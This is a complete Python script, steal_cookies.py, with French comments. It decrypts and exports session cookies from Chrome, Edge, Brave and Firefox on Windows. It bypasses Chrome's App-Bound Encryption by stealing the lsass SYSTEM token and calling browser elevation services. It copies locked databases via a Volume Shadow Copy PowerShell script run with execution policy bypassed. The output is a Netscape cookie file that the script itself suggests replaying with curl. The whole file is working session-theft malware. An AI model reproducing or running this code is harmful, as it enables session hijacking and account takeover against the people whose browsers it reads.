#!/usr/bin/env python3
"""
steal_cookies.py — export des cookies de session des navigateurs Windows.

Prototype autonome : ne modifie pas ../chrome-passwords/decrypt_chrome_password.py.
Les fonctions DPAPI / App-Bound Encryption (v10 / v20) sont reprises de ce
script (mêmes constantes, même logique), puis étendues à la table `cookies`.

Navigateurs :
  - Chrome, Chrome Beta, Edge, Brave (cookies chiffrés, SQLite)
  - Firefox (cookies en clair, SQLite)

Sorties (par défaut dans ./outputs/) :
  - cookies.txt   format Netscape, importable dans un navigateur ou `curl -b`
  - cookies.csv   inspection lisible
  - cookies.json  version machine

Windows uniquement. Dépendances :
    pip install pywin32 pycryptodomex

Les cookies v20 (Chrome/Edge récents) et la copie des bases verrouillées par
un navigateur ouvert nécessitent les droits administrateur. Le script le
signale et continue avec ce qu'il peut lire.
"""

import argparse
import base64
import configparser
import csv
import ctypes
import glob
import hashlib
import json
import os
import shutil
import sqlite3
import struct
import subprocess
import sys
import tempfile
import time
import uuid
from collections import Counter
from contextlib import contextmanager
from ctypes import wintypes
from urllib.parse import urlparse

try:
    from Cryptodome.Cipher import AES, ChaCha20_Poly1305
    import win32crypt
except ImportError:
    sys.stderr.write(
        "Dépendances manquantes. Lance :\n"
        "    python -m pip install pywin32 pycryptodomex\n")
    raise

LOCALAPPDATA = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")
HERE = os.path.dirname(os.path.abspath(__file__))

# ---------------------------------------------------------------------------
# Constantes reprises de chrome-passwords/decrypt_chrome_password.py
# ---------------------------------------------------------------------------
# name, User Data dir, Elevator (IID, DecryptData vtable slot) list
CHROMIUM_BROWSERS = [
    ("Chrome", os.path.join(LOCALAPPDATA, r"Google\Chrome\User Data"), [
        ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),   # IElevator2Chrome
        ("{463ABECF-410D-407F-8AF5-0DF35A005CC8}", 5),   # IElevatorChrome
    ]),
    ("Chrome Beta", os.path.join(LOCALAPPDATA, r"Google\Chrome Beta\User Data"), [
        ("{B96A14B8-D0B0-44D8-BA68-2385B2A03254}", 5),
        ("{A2721D66-376E-4D2F-9F0F-9070E9A42B5F}", 5),
    ]),
    ("Edge", os.path.join(LOCALAPPDATA, r"Microsoft\Edge\User Data"), [
        ("{8F7B6792-784D-4047-845D-1782EFBEF205}", 8),   # IElevator2Edge
        ("{C9C2B807-7731-4F34-81B7-44FF7779522B}", 8),   # IElevatorEdge
    ]),
    ("Brave", os.path.join(LOCALAPPDATA, r"BraveSoftware\Brave-Browser\User Data"), [
        ("{F396861E-0C8E-4C71-8256-2FAE6D759CE9}", 5),
        ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),
    ]),
]

CHROME_ELEVATOR_CLSIDS = {
    "Chrome": "{708860E0-F641-4611-8895-7D867DD3675B}",
    "Chrome Beta": "{DD2646BA-3707-4BF8-B9A7-038691A68FC2}",
    "Edge": "{1FCBE96C-1697-43AF-9140-2897C7C69767}",
    "Brave": "{576B31AF-6369-4B6B-8560-E4B203A97A8B}",
}

# Static keys used by Chrome's ABE post-processing (flags 1/2)
ABE_AES_KEY = bytes.fromhex("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")
ABE_CHACHA_KEY = bytes.fromhex("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660")
ABE_XOR_KEY1 = bytes.fromhex("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390")
ABE_XOR_KEY2 = bytes.fromhex("208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158")


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


# ---------------------------------------------------------------------------
# DPAPI / SYSTEM impersonation (repris tel quel)
# ---------------------------------------------------------------------------
def dpapi_unprotect(data):
    return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]


@contextmanager
def impersonate_system():
    import win32api
    import win32con
    import win32process
    import win32security

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    kernel32.QueryFullProcessImageNameW.argtypes = [
        wintypes.HANDLE, wintypes.DWORD, wintypes.LPWSTR,
        ctypes.POINTER(wintypes.DWORD)]
    kernel32.QueryFullProcessImageNameW.restype = wintypes.BOOL

    proc_token = win32security.OpenProcessToken(
        win32api.GetCurrentProcess(),
        win32con.TOKEN_ADJUST_PRIVILEGES | win32con.TOKEN_QUERY)
    try:
        win32security.AdjustTokenPrivileges(proc_token, False, [(
            win32security.LookupPrivilegeValue(None, win32security.SE_DEBUG_NAME),
            win32con.SE_PRIVILEGE_ENABLED)])
    finally:
        win32api.CloseHandle(proc_token)

    lsass = None
    for pid in win32process.EnumProcesses():
        if pid == 0:
            continue
        try:
            h = win32api.OpenProcess(win32con.PROCESS_QUERY_LIMITED_INFORMATION,
                                     False, pid)
        except Exception:
            continue
        try:
            buf = ctypes.create_unicode_buffer(1024)
            size = wintypes.DWORD(len(buf))
            if kernel32.QueryFullProcessImageNameW(int(h), 0, buf, ctypes.byref(size)):
                if os.path.basename(buf.value).lower() == "lsass.exe":
                    lsass = h
                    break
        finally:
            if lsass is not h:
                win32api.CloseHandle(h)
    if lsass is None:
        raise RuntimeError("lsass.exe not found (are you admin?)")

    lsass_token = None
    imp_token = None
    try:
        lsass_token = win32security.OpenProcessToken(
            lsass, win32con.TOKEN_DUPLICATE | win32con.TOKEN_QUERY)
        imp_token = win32security.DuplicateTokenEx(
            ExistingToken=lsass_token,
            ImpersonationLevel=win32security.SecurityImpersonation,
            DesiredAccess=0x02000000,          # MAXIMUM_ALLOWED
            TokenType=win32security.TokenImpersonation,
            TokenAttributes=None)
        win32security.SetThreadToken(None, imp_token)
        yield
    finally:
        try:
            win32security.SetThreadToken(None, None)
        except Exception:
            pass
        for handle in (imp_token, lsass_token, lsass):
            if handle is not None:
                try:
                    win32api.CloseHandle(handle)
                except Exception:
                    pass


# ---------------------------------------------------------------------------
# Chrome App-Bound key (v20) (repris tel quel)
# ---------------------------------------------------------------------------
def cng_decrypt(data, key_name):
    ncrypt = ctypes.WinDLL("ncrypt")
    ncrypt.NCryptOpenStorageProvider.argtypes = [
        ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR, wintypes.DWORD]
    ncrypt.NCryptOpenKey.argtypes = [
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR,
        wintypes.DWORD, wintypes.DWORD]
    ncrypt.NCryptDecrypt.argtypes = [
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_ubyte), wintypes.DWORD,
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_ubyte), wintypes.DWORD,
        ctypes.POINTER(wintypes.DWORD), wintypes.DWORD]
    ncrypt.NCryptFreeObject.argtypes = [ctypes.c_void_p]

    prov, key = ctypes.c_void_p(), ctypes.c_void_p()
    try:
        status = ncrypt.NCryptOpenStorageProvider(
            ctypes.byref(prov), "Microsoft Software Key Storage Provider", 0)
        if status != 0:
            raise OSError("NCryptOpenStorageProvider: 0x%08X" % (status & 0xFFFFFFFF))
        status = ncrypt.NCryptOpenKey(prov, ctypes.byref(key), key_name, 0, 0)
        if status != 0:
            raise OSError("NCryptOpenKey(%s): 0x%08X" % (key_name, status & 0xFFFFFFFF))

        buf = (ctypes.c_ubyte * len(data)).from_buffer_copy(data)
        size = wintypes.DWORD(0)
        status = ncrypt.NCryptDecrypt(key, buf, len(data), None, None, 0,
                                      ctypes.byref(size), 0x40)
        if status != 0:
            raise OSError("NCryptDecrypt(size): 0x%08X" % (status & 0xFFFFFFFF))
        out = (ctypes.c_ubyte * size.value)()
        status = ncrypt.NCryptDecrypt(key, buf, len(data), None, out, size.value,
                                      ctypes.byref(size), 0x40)
        if status != 0:
            raise OSError("NCryptDecrypt: 0x%08X" % (status & 0xFFFFFFFF))
        return bytes(out[:size.value])
    finally:
        if key:
            ncrypt.NCryptFreeObject(key)
        if prov:
            ncrypt.NCryptFreeObject(prov)


def _aes_gcm(key, iv, ct, tag):
    return AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct, tag)


def parse_key_blob(blob):
    if len(blob) < 9:
        raise ValueError("ABE key blob too short")
    header_len = struct.unpack("<I", blob[:4])[0]
    pos = 4 + header_len
    content_len = struct.unpack("<I", blob[pos:pos + 4])[0]
    pos += 4
    content = blob[pos:pos + content_len]
    if len(content) != content_len or pos + content_len != len(blob):
        raise ValueError("malformed ABE key blob")
    if content_len == 32:
        # Edge (v20, recent builds) stores the raw AES key with no flag byte.
        return content
    flag = content[0]
    if flag == 1:
        return _aes_gcm(ABE_AES_KEY, content[1:13], content[13:45], content[45:61])
    if flag == 2:
        return ChaCha20_Poly1305.new(key=ABE_CHACHA_KEY, nonce=content[1:13]).decrypt_and_verify(
            content[13:45], content[45:61])
    if flag in (3, 4):
        enc_key = content[1:33]
        iv, ct, tag = content[33:45], content[45:77], content[77:93]
        cng_name = "Google Chromekey1" if flag == 3 else "Google Chromekey2"
        xor_key = ABE_XOR_KEY1 if flag == 3 else ABE_XOR_KEY2
        with impersonate_system():
            real_key = cng_decrypt(enc_key, cng_name)
        aes_key = bytes(a ^ b for a, b in zip(real_key, xor_key))
        return _aes_gcm(aes_key, iv, ct, tag)
    raise ValueError("unsupported ABE content flag %d" % flag)


def get_app_bound_key_system(raw):
    with impersonate_system():
        outer = dpapi_unprotect(raw)      # SYSTEM DPAPI
    inner = dpapi_unprotect(outer)        # user DPAPI
    if len(inner) == 32:                  # Edge/Brave/Chromium: raw key
        return inner
    return parse_key_blob(inner)


class GUID(ctypes.Structure):
    _fields_ = [("Data1", wintypes.DWORD), ("Data2", wintypes.WORD),
                ("Data3", wintypes.WORD), ("Data4", ctypes.c_ubyte * 8)]


def _guid(text):
    g = GUID()
    ctypes.memmove(ctypes.byref(g), uuid.UUID(text).bytes_le, 16)
    return g


def get_app_bound_key_com(raw, browser, elevator):
    """Fallback via l'Elevation Service du navigateur (souvent capricieux)."""
    ole32 = ctypes.WinDLL("ole32")
    oleaut32 = ctypes.WinDLL("oleaut32")
    ole32.CoInitializeEx(None, 2)
    ole32.CoCreateInstance.restype = ctypes.c_long
    ole32.CoCreateInstance.argtypes = [
        ctypes.POINTER(GUID), ctypes.c_void_p, wintypes.DWORD,
        ctypes.POINTER(GUID), ctypes.POINTER(ctypes.c_void_p)]
    ole32.CoSetProxyBlanket.restype = ctypes.c_long
    ole32.CoSetProxyBlanket.argtypes = [
        ctypes.c_void_p, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p,
        wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, wintypes.DWORD]
    oleaut32.SysAllocStringByteLen.restype = ctypes.c_void_p
    oleaut32.SysAllocStringByteLen.argtypes = [ctypes.c_char_p, ctypes.c_uint]
    oleaut32.SysStringByteLen.restype = ctypes.c_uint
    oleaut32.SysStringByteLen.argtypes = [ctypes.c_void_p]
    oleaut32.SysFreeString.argtypes = [ctypes.c_void_p]

    clsid = _guid(CHROME_ELEVATOR_CLSIDS[browser])
    last = None
    for iid_text, slot in elevator:
        obj = ctypes.c_void_p()
        hr = ole32.CoCreateInstance(ctypes.byref(clsid), None, 4,
                                    ctypes.byref(_guid(iid_text)), ctypes.byref(obj))
        if hr != 0:
            last = hr
            continue
        try:
            ole32.CoSetProxyBlanket(obj, 0xFFFFFFFF, 0xFFFFFFFF, None, 6, 3, None, 0x20)
            vtable = ctypes.cast(
                ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0],
                ctypes.POINTER(ctypes.c_void_p))
            decrypt = ctypes.WINFUNCTYPE(
                ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p,
                ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(wintypes.DWORD)
            )(vtable[slot])
            bstr_in = oleaut32.SysAllocStringByteLen(raw, len(raw))
            bstr_out = ctypes.c_void_p()
            err = wintypes.DWORD(0)
            hr = decrypt(obj, bstr_in, ctypes.byref(bstr_out), ctypes.byref(err))
            oleaut32.SysFreeString(bstr_in)
            if hr != 0:
                last = hr
                continue
            size = oleaut32.SysStringByteLen(bstr_out)
            key = ctypes.string_at(bstr_out, size)
            oleaut32.SysFreeString(bstr_out)
            return key
        finally:
            vtable = ctypes.cast(
                ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0],
                ctypes.POINTER(ctypes.c_void_p))
            ctypes.WINFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p)(vtable[2])(obj)
    raise OSError("DecryptData failed (0x%08X)" % ((last or 1) & 0xFFFFFFFF))


def aes_gcm_decrypt(blob, key):
    return AES.new(key, AES.MODE_GCM, nonce=blob[3:15]).decrypt_and_verify(
        blob[15:-16], blob[-16:])


def decrypt_value(blob, dpapi_key, app_key):
    """Déchiffre une valeur Chromium brute (sans le préfixe de hash des cookies)."""
    if not blob or not isinstance(blob, (bytes, bytearray)):
        return ""
    prefix = bytes(blob[:3])
    try:
        if prefix in (b"v10", b"v11"):
            return aes_gcm_decrypt(blob, dpapi_key).decode("utf-8") if dpapi_key else ""
        if prefix == b"v20":
            return aes_gcm_decrypt(blob, app_key).decode("utf-8") if app_key else ""
        return dpapi_unprotect(bytes(blob)).decode("utf-8")   # pre-Chrome 80
    except Exception:
        return ""


def decrypt_cookie_value(blob, host, dpapi_key, app_key):
    """
    Déchiffre un cookie Chromium.

    Depuis Chrome 80, le clair n'est pas seulement la valeur : il commence par
    SHA256(host_key) sur 32 octets, suivi de la valeur du cookie. Sans retirer
    ce préfixe, le décodage UTF-8 échoue (ou donne des octets binaires).
    """
    if not blob or not isinstance(blob, (bytes, bytearray)):
        return ""
    prefix = bytes(blob[:3])
    try:
        if prefix in (b"v10", b"v11"):
            raw = aes_gcm_decrypt(blob, dpapi_key) if dpapi_key else None
        elif prefix == b"v20":
            raw = aes_gcm_decrypt(blob, app_key) if app_key else None
        else:
            raw = dpapi_unprotect(bytes(blob))                # pre-Chrome 80
    except Exception:
        return ""
    if raw is None:
        return ""

    if prefix in (b"v10", b"v11", b"v20") and len(raw) >= 32:
        host = host or ""
        candidates = (host, host.lstrip("."))
        if raw[:32] in {hashlib.sha256(h.encode()).digest() for h in candidates}:
            raw = raw[32:]
        else:
            # Version qui hashe un autre variant du host : on retire le
            # préfixe si le reste est du texte UTF-8 et pas le tout.
            try:
                raw.decode("utf-8")
            except UnicodeDecodeError:
                raw = raw[32:]
    return raw.decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# Copie d'une base SQLite, même verrouillée par le navigateur
# ---------------------------------------------------------------------------
def _ps_quote(text):
    return "'" + str(text).replace("'", "''") + "'"


VSS_SCRIPT = """\
$ErrorActionPreference = 'Stop'
$Src = {src}
$Dst = {dst}
$Pattern = {pattern}
$volume = [IO.Path]::GetPathRoot($Src)
$rel = $Src.Substring($volume.Length)
$r = Invoke-CimMethod -ClassName Win32_ShadowCopy -MethodName Create -Arguments @{{ Volume = $volume; Context = 'ClientAccessible' }}
if ($r.ReturnValue -ne 0) {{ throw "VSS create failed rc=$($r.ReturnValue)" }}
$sc = Get-CimInstance Win32_ShadowCopy | Where-Object {{ $_.ID -eq $r.ShadowID }}
try {{
    if (-not $sc) {{ throw 'snapshot not found' }}
    $snapDir = "$($sc.DeviceObject)\\$rel"
    if (-not (Test-Path -LiteralPath $snapDir)) {{ throw "snapshot dir not found: $snapDir" }}
    $items = @(Get-ChildItem -LiteralPath $snapDir -Filter $Pattern)
    if ($items.Count -eq 0) {{ throw "no $Pattern in snapshot" }}
    $items | Copy-Item -Destination $Dst -Force
}} finally {{
    if ($sc) {{ $sc | Remove-CimInstance -ErrorAction SilentlyContinue }}
}}
"""


def vss_copy_dir(src_dir, dst_dir, pattern):
    """Copie src_dir/<pattern> depuis un cliché VSS. Nécessite l'admin."""
    script = VSS_SCRIPT.format(
        src=_ps_quote(src_dir), dst=_ps_quote(dst_dir), pattern=_ps_quote(pattern))
    ps1 = os.path.join(dst_dir, "_vss.ps1")
    with open(ps1, "w", encoding="utf-8-sig") as f:
        f.write(script)
    proc = subprocess.run(
        ["powershell.exe", "-NoProfile", "-NonInteractive",
         "-ExecutionPolicy", "Bypass", "-File", ps1],
        capture_output=True, text=True, timeout=90)
    if proc.returncode != 0:
        detail = (proc.stderr or proc.stdout or "").strip()
        raise RuntimeError("VSS copy failed: %s" % (detail or "rc=%d" % proc.returncode))


def stage_sqlite(db_path, pattern):
    """
    Copie la base (+ wal/shm/journal) dans un dossier temporaire.
    Retourne (chemin_copie, dossier_temporaire, erreur).
    """
    tmpdir = tempfile.mkdtemp(prefix="cookie_stage_")
    dst = os.path.join(tmpdir, os.path.basename(db_path))
    try:
        for suffix in ("", "-wal", "-shm", "-journal"):
            src = db_path + suffix
            if os.path.exists(src):
                shutil.copy2(src, dst + suffix)
        if os.path.isfile(dst):
            return dst, tmpdir, None
    except (PermissionError, OSError) as exc:
        first_error = exc
    else:
        first_error = OSError("copie incomplète")

    # Base verrouillée : cliché VSS (admin requis)
    if is_admin():
        try:
            vss_copy_dir(os.path.dirname(db_path), tmpdir, pattern)
            if os.path.isfile(dst):
                return dst, tmpdir, None
        except Exception as exc:
            first_error = exc

    shutil.rmtree(tmpdir, ignore_errors=True)
    return None, None, str(first_error)


# ---------------------------------------------------------------------------
# Lecture des cookies
# ---------------------------------------------------------------------------
def chrome_us_to_unix(us):
    try:
        us = int(us or 0)
    except (TypeError, ValueError):
        return 0
    if us <= 0:
        return 0
    return int(us / 1_000_000 - 11644473600)


def _iso(ts):
    if not ts:
        return ""
    try:
        return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(ts))
    except (OverflowError, OSError, ValueError):
        return ""


def _host_matches(host, domain):
    if not domain:
        return True
    host = (host or "").lower().lstrip(".")
    domain = domain.lower().lstrip(".")
    return host == domain or host.endswith("." + domain)


def _is_expired(expires, include_expired):
    return bool(expires) and not include_expired and expires < int(time.time())


def load_chromium_keys(name, user_data, elevator):
    state_path = os.path.join(user_data, "Local State")
    if not os.path.isfile(state_path):
        return None, None, "Local State absent"
    try:
        with open(state_path, encoding="utf-8") as f:
            state = json.load(f)
    except Exception as exc:
        return None, None, "Local State illisible: %s" % exc

    dpapi_key = None
    try:
        blob = base64.b64decode(state["os_crypt"]["encrypted_key"])
        dpapi_key = dpapi_unprotect(blob[5:] if blob[:5] == b"DPAPI" else blob)
    except Exception:
        pass

    app_key, app_error = None, None
    if "app_bound_encrypted_key" in state.get("os_crypt", {}):
        raw = base64.b64decode(state["os_crypt"]["app_bound_encrypted_key"])
        raw = raw[4:] if raw[:4] == b"APPB" else raw
        errors = []
        if is_admin():
            try:
                app_key = get_app_bound_key_system(raw)
            except Exception as exc:
                errors.append("SYSTEM: %s" % exc)
        if app_key is None:
            try:
                app_key = get_app_bound_key_com(raw, name, elevator)
            except Exception as exc:
                errors.append("COM: %s" % exc)
        if app_key is None:
            app_error = "; ".join(errors)
    return dpapi_key, app_key, app_error


def read_chromium_cookies(name, user_data, elevator, domain, include_expired,
                          stats, quiet=False):
    rows = []
    if not os.path.isdir(user_data):
        return rows

    dpapi_key, app_key, key_error = load_chromium_keys(name, user_data, elevator)
    state = "v20: %s" % ("ok" if app_key else (key_error or "clé absente"))
    if not quiet:
        print("[%s] %s" % (name, state))

    for profile in sorted(os.listdir(user_data)):
        profile_dir = os.path.join(user_data, profile)
        if not os.path.isdir(profile_dir):
            continue
        db_path = os.path.join(profile_dir, "Network", "Cookies")
        if not os.path.isfile(db_path):
            db_path = os.path.join(profile_dir, "Cookies")
        if not os.path.isfile(db_path):
            continue

        staged, tmpdir, error = stage_sqlite(db_path, "Cookies*")
        if not staged:
            stats["locked"].append("%s/%s (%s)" % (name, profile, error))
            if not quiet:
                print("[%s/%s] base verrouillée ou illisible: %s"
                      % (name, profile, error))
            continue

        try:
            conn = sqlite3.connect(staged)
            cols = {r[1] for r in conn.execute("PRAGMA table_info(cookies)")}

            def col(field, default="NULL"):
                return field if field in cols else default

            query = (
                "SELECT {host}, {name}, {value}, {enc}, {path}, {exp}, {sec}, "
                "{http}, {ss}, {has_exp}, {persist} FROM cookies"
            ).format(
                host=col("host_key"), name=col("name"),
                value=col("value", "''"), enc=col("encrypted_value", "''"),
                path=col("path", "'/'"), exp=col("expires_utc", "0"),
                sec=col("is_secure", "0"), http=col("is_httponly", "0"),
                ss=col("samesite", "-1"), has_exp=col("has_expires", "1"),
                persist=col("is_persistent", "1"))
            raw_rows = conn.execute(query).fetchall()
        except sqlite3.Error as exc:
            stats["locked"].append("%s/%s (SQLite: %s)" % (name, profile, exc))
            if not quiet:
                print("[%s/%s] SQLite: %s" % (name, profile, exc))
            continue
        finally:
            try:
                conn.close()
            except Exception:
                pass
            shutil.rmtree(tmpdir, ignore_errors=True)

        count = 0
        for host, cname, plain, enc, path, exp_us, secure, http_only, samesite, has_exp, persistent in raw_rows:
            if not _host_matches(host, domain):
                continue
            expires = chrome_us_to_unix(exp_us) if has_exp and persistent else 0
            if _is_expired(expires, include_expired):
                continue
            value = ""
            if enc:
                value = decrypt_cookie_value(bytes(enc), host, dpapi_key, app_key)
                prefix = bytes(enc[:3])
                if not value and prefix == b"v20":
                    stats["skipped_v20"] += 1
                elif not value and prefix in (b"v10", b"v11"):
                    stats["skipped_v10"] += 1
            if not value and plain:
                value = plain
            rows.append({
                "browser": name,
                "profile": profile,
                "host": host or "",
                "name": cname or "",
                "value": value,
                "path": path or "/",
                "expires": expires,
                "expires_iso": _iso(expires),
                "secure": bool(secure),
                "httponly": bool(http_only),
                "samesite": {-1: "", 0: "None", 1: "Lax", 2: "Strict"}.get(
                    int(samesite or -1), ""),
            })
            count += 1
        stats["profiles"] += 1
        if not quiet:
            print("[%s/%s] %d cookie(s)" % (name, profile, count))
    return rows


def firefox_profile_dirs():
    roots = [os.path.join(APPDATA, r"Mozilla\Firefox"),
             os.path.join(LOCALAPPDATA, r"Mozilla\Firefox")]
    found = set()
    for root in roots:
        if not os.path.isdir(root):
            continue
        ini = os.path.join(root, "profiles.ini")
        if os.path.isfile(ini):
            cfg = configparser.ConfigParser()
            try:
                cfg.read(ini, encoding="utf-8", errors="replace")
            except Exception:
                pass
            for section in cfg.sections():
                if not section.lower().startswith("profile"):
                    continue
                rel = cfg.get(section, "IsRelative", fallback="1").strip() == "1"
                path = cfg.get(section, "Path", fallback="").strip()
                if not path:
                    continue
                path = path.replace("/", os.sep)
                found.add(os.path.normpath(
                    os.path.join(root, path) if rel else path))
        for path in glob.glob(os.path.join(root, "Profiles", "*")):
            found.add(os.path.normpath(path))
    return [p for p in sorted(found)
            if os.path.isfile(os.path.join(p, "cookies.sqlite"))]


def read_firefox_cookies(domain, include_expired, stats, quiet=False):
    rows = []
    for profile in firefox_profile_dirs():
        db_path = os.path.join(profile, "cookies.sqlite")
        staged, tmpdir, error = stage_sqlite(db_path, "cookies.sqlite*")
        if not staged:
            stats["locked"].append("Firefox/%s (%s)" % (os.path.basename(profile), error))
            if not quiet:
                print("[Firefox/%s] base verrouillée ou illisible: %s"
                      % (os.path.basename(profile), error))
            continue
        try:
            conn = sqlite3.connect(staged)
            raw_rows = conn.execute(
                "SELECT host, name, value, path, expiry, isSecure, isHttpOnly "
                "FROM moz_cookies").fetchall()
        except sqlite3.Error as exc:
            stats["locked"].append("Firefox/%s (SQLite: %s)"
                                   % (os.path.basename(profile), exc))
            continue
        finally:
            try:
                conn.close()
            except Exception:
                pass
            shutil.rmtree(tmpdir, ignore_errors=True)

        count = 0
        for host, cname, value, path, expires, secure, http_only in raw_rows:
            if not _host_matches(host, domain):
                continue
            expires = int(expires or 0)
            if _is_expired(expires, include_expired):
                continue
            rows.append({
                "browser": "Firefox",
                "profile": os.path.basename(profile),
                "host": host or "",
                "name": cname or "",
                "value": value or "",
                "path": path or "/",
                "expires": expires,
                "expires_iso": _iso(expires),
                "secure": bool(secure),
                "httponly": bool(http_only),
                "samesite": "",
            })
            count += 1
        stats["profiles"] += 1
        if not quiet:
            print("[Firefox/%s] %d cookie(s)" % (os.path.basename(profile), count))
    return rows


# ---------------------------------------------------------------------------
# Export
# ---------------------------------------------------------------------------
def _clean(text):
    return str(text or "").replace("\t", " ").replace("\r", " ").replace("\n", " ")


def write_exports(rows, out_dir, formats):
    os.makedirs(out_dir, exist_ok=True)
    written = []
    rows = sorted(rows, key=lambda r: (r["browser"], r["host"], r["name"], r["path"]))

    if "txt" in formats:
        path = os.path.join(out_dir, "cookies.txt")
        with open(path, "w", encoding="utf-8", newline="\n") as f:
            f.write("# Netscape HTTP Cookie File\n")
            f.write("# Generated by steal-cookie on %s\n"
                    % time.strftime("%Y-%m-%d %H:%M:%S"))
            f.write("# Importable in a browser or usable with: curl -b cookies.txt URL\n")
            for r in rows:
                host = r["host"] or ""
                flag = "TRUE" if host.startswith(".") else "FALSE"
                domain = ("#HttpOnly_" + host) if r["httponly"] else host
                f.write("\t".join([
                    domain, flag, _clean(r["path"] or "/"),
                    "TRUE" if r["secure"] else "FALSE",
                    str(r["expires"] or 0), _clean(r["name"]), _clean(r["value"]),
                ]) + "\n")
        written.append(path)

    if "csv" in formats:
        path = os.path.join(out_dir, "cookies.csv")
        with open(path, "w", newline="", encoding="utf-8-sig") as f:
            writer = csv.writer(f)
            writer.writerow(["browser", "profile", "host", "name", "value",
                             "path", "expires", "expires_iso", "secure",
                             "httponly", "samesite"])
            for r in rows:
                writer.writerow([r["browser"], r["profile"], r["host"], r["name"],
                                 r["value"], r["path"], r["expires"],
                                 r["expires_iso"], int(r["secure"]),
                                 int(r["httponly"]), r["samesite"]])
        written.append(path)

    if "json" in formats:
        path = os.path.join(out_dir, "cookies.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(rows, f, ensure_ascii=False, indent=2)
        written.append(path)
    return written


def parse_domain(value):
    if not value:
        return None
    value = value.strip()
    if "://" in value:
        value = urlparse(value).hostname or value
    return value.strip(".").lower()


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Export cookies from Chrome, Edge, Brave and Firefox.")
    parser.add_argument("--browser", default="",
                        help="Chrome,Edge,Brave,Firefox (défaut: tous)")
    parser.add_argument("--domain", default="",
                        help="ne garder qu'un domaine (ex: google.com)")
    parser.add_argument("--out", default=os.path.join(HERE, "outputs"),
                        help="dossier de sortie (défaut: ./outputs)")
    parser.add_argument("--format", default="txt,csv,json",
                        help="txt,csv,json ou all (défaut: les trois)")
    parser.add_argument("--include-expired", action="store_true",
                        help="garder les cookies expirés")
    parser.add_argument("--top", type=int, default=10,
                        help="nombre d'hôtes à afficher (défaut: 10)")
    parser.add_argument("--quiet", action="store_true",
                        help="moins de détails")
    args = parser.parse_args(argv)

    try:
        sys.stdout.reconfigure(errors="replace")
    except Exception:
        pass

    formats = set()
    for part in args.format.split(","):
        part = part.strip().lower()
        if part == "all":
            formats.update({"txt", "csv", "json"})
        elif part in {"txt", "csv", "json"}:
            formats.add(part)
    if not formats:
        parser.error("--format doit contenir txt, csv, json ou all")

    wanted = {b.strip().lower() for b in args.browser.split(",") if b.strip()}
    domain = parse_domain(args.domain)

    print("Administrateur : %s" % ("oui" if is_admin() else "non"))
    if not is_admin():
        print("  (v20 et bases verrouillées : relancer en administrateur)")

    stats = {"profiles": 0, "skipped_v20": 0, "skipped_v10": 0, "locked": []}
    rows = []

    for name, user_data, elevator in CHROMIUM_BROWSERS:
        if wanted and name.lower() not in wanted:
            continue
        if not os.path.isdir(user_data):
            continue
        rows.extend(read_chromium_cookies(
            name, user_data, elevator, domain, args.include_expired,
            stats, quiet=args.quiet))

    if (not wanted or "firefox" in wanted) and os.path.isdir(
            os.path.join(APPDATA, r"Mozilla\Firefox")):
        rows.extend(read_firefox_cookies(
            domain, args.include_expired, stats, quiet=args.quiet))

    if not rows:
        print("\nAucun cookie récupéré.")
        if stats["locked"]:
            print("Bases verrouillées :")
            for item in stats["locked"]:
                print("  - %s" % item)
        return 2

    written = write_exports(rows, args.out, formats)
    print("\n%d cookie(s) récupéré(s), %d profil(s) lu(s)." %
          (len(rows), stats["profiles"]))
    if stats["skipped_v20"]:
        if is_admin():
            print("%d cookie(s) v20 sans valeur déchiffrable (vide ou format inattendu)."
                  % stats["skipped_v20"])
        else:
            print("%d cookie(s) v20 ignoré(s) — relance en administrateur."
                  % stats["skipped_v20"])
    if stats["skipped_v10"]:
        print("%d cookie(s) v10 ignoré(s) — clé DPAPI indisponible."
              % stats["skipped_v10"])
    if stats["locked"]:
        print("Bases verrouillées :")
        for item in stats["locked"]:
            print("  - %s" % item)

    by_browser = Counter(r["browser"] for r in rows)
    print("Par navigateur : " + " | ".join(
        "%s: %d" % (name, n) for name, n in sorted(by_browser.items())))

    if not args.quiet and args.top > 0:
        print("\nHôtes les plus représentés :")
        for host, n in Counter(r["host"] for r in rows).most_common(args.top):
            print("  %-42s %d" % (host, n))

    print("\nFichiers :")
    for path in written:
        print("  %s" % os.path.abspath(path))
    print("\nRejouer :  curl -b \"%s\" https://exemple.com/" %
          os.path.abspath(os.path.join(args.out, "cookies.txt")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
